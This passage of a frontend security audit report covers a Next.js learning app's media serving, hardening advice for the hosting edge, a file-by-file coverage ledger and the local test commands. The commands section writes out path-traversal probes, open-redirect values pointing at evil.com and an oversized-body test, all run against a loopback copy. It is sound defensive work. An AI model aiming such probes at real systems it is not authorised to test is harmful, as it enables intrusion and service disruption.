- Confidence: Confirmed (read `backend/lessons/views.py:MediaView`, `backend/graph/media/downloader.py`)
- Category: security
- Where: `backend/lessons/views.py:780-812`, `backend/graph/media/downloader.py:21-24,92-96`
- Evidence: media is downloaded by the server and served from `/api/media/{id}?exp&sig` with an HMAC; the downloader accepts only PNG, JPEG, GIF and WebP by magic bytes (never SVG), and the response has `X-Content-Type-Options: nosniff`. So a hostile image URL or a hostile SVG from a media search cannot become script in the app origin, and the learner's browser never contacts Giphy. Inline SVG diagrams come from generated code and run inside the sandbox.
- Impact: none.
- Recommended fix: keep the magic-byte list closed; add `Content-Security-Policy: sandbox` and `Content-Disposition: inline` to the media response as a second line.
- Fix size: S
- Related: F3-002

## 4. What's good

- `Markdown` has no `rehype-raw`, no `allowDangerousHtml`, react-markdown's default `urlTransform` (drops `javascript:`, `data:`, `vbscript:`), KaTeX with `trust:false`; all 34 payloads inert.
- Only three `dangerouslySetInnerHTML` in the repo: KaTeX output, highlight.js output (the fallback path escapes `& < >`), and the chart `<style>` built from a closed set of four series keys. No `innerHTML`, `eval`, `document.write`, `window.open`, `rehype-raw` or `srcdoc` other than the harness.
- `LessonSandbox` uses `sandbox="allow-scripts"` without `allow-same-origin`, and `SandboxMessages.from` checks `event.source` and reshapes each message; the harness CSP blocks `connect-src`, frames, forms and `base`.
- The API client: same-origin only, CSRF header on unsafe methods, one guarded refresh, no tokens in JavaScript.
- Payments: the browser sends no amount; Razorpay and Stripe checkouts start from a server-made order; success is never taken from the browser (`handler` only navigates to the return page, which asks the server).
- The proxy builds the target from a fixed origin, never follows redirects, rewrites `X-Forwarded-For` from the trusted hop, and tolerates traversal probes.
- Fonts are self-hosted at build; no analytics; third-party scripts load on demand (Turnstile only when the check is on, Razorpay only on pressing Buy).

## 5. For D1 (nginx or hosting platform)

1. Send these headers at the edge on every response: `Strict-Transport-Security: max-age=31536000; includeSubDomains`, `X-Content-Type-Options: nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`, `Permissions-Policy`, and `Content-Security-Policy` with `frame-ancestors 'none'` (F3-002); remove `X-Powered-By`. Do not let nginx add a CSP that breaks the lesson iframe (see the `srcdoc` inheritance trap in F3-002).
2. `client_max_body_size` of a few hundred KB on `/api/` (F3-006), and request/header timeouts. The Next proxy buffers whole bodies.
3. Overwrite `X-Forwarded-For` with the real client address and set `EDGE_PROXY_HOPS` to the number of proxies; the frontend takes the entry that many places from the right (F3-008).
4. Set `AUTH_COOKIE_SECURE=true` (default is `false` and nothing fails on it), `DJANGO_CSRF_TRUSTED_ORIGINS` to the public https origin(s), `DJANGO_ALLOWED_HOSTS`, `AUTH_PUBLIC_BASE_URL`, and make Django trust the forwarded scheme only if intended (no `SECURE_PROXY_SSL_HEADER` is set today).
5. Block `/admin` and `/api/docs`, `/api/schema` from the public internet or put them behind a login or an IP allow-list: the proxy forwards anything under `/api/`, so the API docs are public, and `NEXT_PUBLIC_DJANGO_ADMIN_URL` advertises the admin path.
6. Build and run the frontend with `next build` and `next start` (F3-007), not the dev image; run it as non-root; keep `.next` and the source out of any served path.
7. Cache: never cache `/api/*`, `/api/session`, or HTML for signed-in routes at the CDN (`Cache-Control: no-store` is already sent on `/api/session`); cache `/_next/static` only.
8. Allow-list outbound hosts of the frontend container to the Django origin only.

## 6. Coverage ledger

Method: the XSS, redirect, storage, cookie, third-party, header and secret sinks were searched across **all 572 files** under `frontend/` (grep for `dangerouslySetInnerHTML`, `innerHTML`, `eval`, `new Function`, `document.write`, `postMessage`, `message` listeners, `window.open`, `location.*`, `router.push/replace`, `localStorage`, `sessionStorage`, `document.cookie`, `target=`, `<a href`, `<iframe`, `<script`, `<img`, `srcDoc`, `NEXT_PUBLIC`, `process.env`, `console.*`, `style={{`, external `https://`, analytics names). Files marked reviewed were read completely; "sink scan" means the search above covered the file, but it was not read line by line.

| Unit | Status |
|---|---|
| `frontend/next.config.ts`, `proxy.ts`, `package.json`, `bun.lock` (versions), `Dockerfile`, `docker-compose.yml` (frontend service) | reviewed |
| `app/api/[...path]/route.ts`, `app/api/session/route.ts` | reviewed (probed live: traversal, headers, size) |
| `lib/safe-redirect.ts`, `lib/route-guard.ts`, `lib/session-probe.ts`, `lib/setup-marker.ts`, `lib/console-gate.ts`, `lib/client-address.ts`, `lib/api.ts` | reviewed |
| `lib/auth-api.ts`, `lib/auth-form.ts` (destination, hrefs), `lib/sign-in-providers.ts`, `lib/captcha.ts`, `components/captcha-widget.tsx`, `components/auth-provider.tsx` | reviewed |
| `app/auth/**` (page, auth-form, verify, reset, forgot, finish) | partial: `page.tsx` files and every `router.push(next)` read; the form bodies were sink-scanned |
| `components/markdown.tsx`, `components/ui/chart.tsx`, `components/console/overview/spend-chart.tsx`, `lib/console-charts.ts` (`ProviderSeries`) | reviewed |
| `components/lessons/lesson-sandbox.tsx`, `lib/sandbox-bridge.ts`, `components/lessons/lesson-viewer.tsx` (message handling, repair, PDF, mailto) | reviewed |
| `frontend/public/sandbox/harness.html`, `sandbox/src/harness.html`, `sandbox/src/runtime.tsx`, `sandbox/src/scope/{host,markdown,figure,code}.ts(x)`, `shell.tsx` (page control) | reviewed |
| `sandbox/src/scope/{blocks,assessment,index}.tsx`, `sandbox/scripts/*` | partial: sink-scanned (no `innerHTML` other than `code.tsx`, no `href`/`src` other than `figure.tsx`); scan and render check belong to B1j/B3g |
| `lib/payments/*` (`checkout-adapters`, `checkout-contract`, `razorpay-checkout`, `script-loader`, `buy-return`, `payments-api`, `types`), `components/payments/use-buy.ts`, `app/buy/return/page.tsx` | reviewed |
| `components/payments/{gateway-picker,one-time-card,plan-card,use-order-watch}`, `lib/payments/{buy-choices,gateway-choices,order-watch,payment-words}`, `app/buy/**` | partial: sink-scanned; amounts traced to the server order |
| `lib/landing/public-landing.ts`, `app/page.tsx`, `app/layout.tsx`, `components/console/console-shell.tsx`, `app/console/(shell)/layout.tsx` | reviewed |
| `lib/page-links.ts`, `lib/followup-links.ts`, `lib/plain-text.ts`, `lib/mailto.ts`, `lib/console-people.ts` (`AdminLinks`), `lib/console-url.ts`, `components/console/people/learners-table.tsx` (admin link), `components/console/runs/run-detail-panel.tsx` (links) | reviewed |
| `content/legal/privacy.md` (cookie table, third parties, security claims) | reviewed |
| `app/console/**` (18 files), `components/console/**` (73 files) | partial: sink-scanned; no `dangerouslySetInnerHTML`, no `href` from data except the reviewed ones; all text through React escaping |
| `components/lessons/**` (49), `components/quizzes/**`, `components/credits/**`, `components/profile/**`, `components/landing/**`, `components/legal/**`, `components/contact/**`, `components/onboarding/**`, `components/ui/**` (other than chart) | partial: sink-scanned; every model-text rendering goes through `Markdown` or plain React text |
| `app/lessons/**`, `app/quizzes/**`, `app/wallet/**`, `app/streak/**`, `app/profile/**`, `app/onboarding/**`, `app/contact`, `app/privacy`, `app/terms`, `app/error.tsx`, `app/global-error.tsx`, `app/not-found.tsx` | partial: sink-scanned; route and `next=` handling read |
| `lib/**` other than the above (about 140 files: view-models, API wrappers, words, forms) | partial: sink-scanned (no network, DOM or storage sink except `lesson-book.ts`, `deck-session.ts`, `onboarding-flow.ts`, `pending-*.ts`, `notice-dismissals.ts`, all UI state) |
| `lib/pdf/*` | partial: text-only rendering with `@react-pdf/renderer`, no HTML |
| Frontend tests (`*.test.ts`, 140 files) | not reviewed (not security-relevant); existing `safe-redirect.test.ts` does not contain the `/.//evil.com` family (see F3-001) |
| Production build output (`.next/static`, source maps, bundle comments, secrets in bundles) | **not reviewed**: a production build was not run (memory, and F1 owns the build); inferred from config only (F3-007, F3-016) |
| Real-browser behaviour (iframe navigation, WebRTC, `router.push("//evil.com")`) | **not reviewed**: no browser allowed in this stage; handed to B3g (F3-001, F3-004) |
| Lesson text through the sandbox's own Markdown | covered by B1j-008 and by the shared react-markdown/KaTeX settings tested here |

## 7. Commands run

```
git diff --stat audit-baseline-2026-11-21 HEAD                         # no difference
git worktree add ../socra-proof-F3 audit-baseline-2026-11-21           # proof worktree, node_modules copied, public/sandbox copied, no .env
python3 docs/audit/2026-11-21/F3/fake_backend.py 18931                 # stand-in for Django, loopback only
NEXT_TELEMETRY_DISABLED=1 DJANGO_API_ORIGIN=http://127.0.0.1:18931 node_modules/.bin/next dev -p 13931 -H 127.0.0.1
curl -s -D - -o /dev/null http://127.0.0.1:13931/                      # headers: none of the security ones
curl ... /api/lessons (cookie, authorization, x-middleware-subrequest) # header forwarding
curl --path-as-is ... /api/%2e%2e/admin/ etc. (9 variants)             # traversal
curl -H 'Cookie: lc_session=1; lc_onboarded=1' -G --data-urlencode next=... /auth   # open redirect, 6 values
curl -X POST --data-binary @60MB.bin /api/lessons                      # body buffering, RSS 492 MB -> 638 MB
curl /sandbox/harness.html, /sandbox/__RUNTIME__                       # harness loaded top-level: placeholders unresolved, 404 for the scripts
bun test components/xss-payloads.test.tsx   (in the worktree)          # 2 pass; output in F3/xss-payloads.out.txt
bun audit (frontend, sandbox)                                           # 51 and 1 advisories
WebSearch / WebFetch: Next.js advisories (Oct, Sep, Nov 2026 releases)
# stopped: next dev, fake backend; removed: ../socra-proof-F3 worktree
```
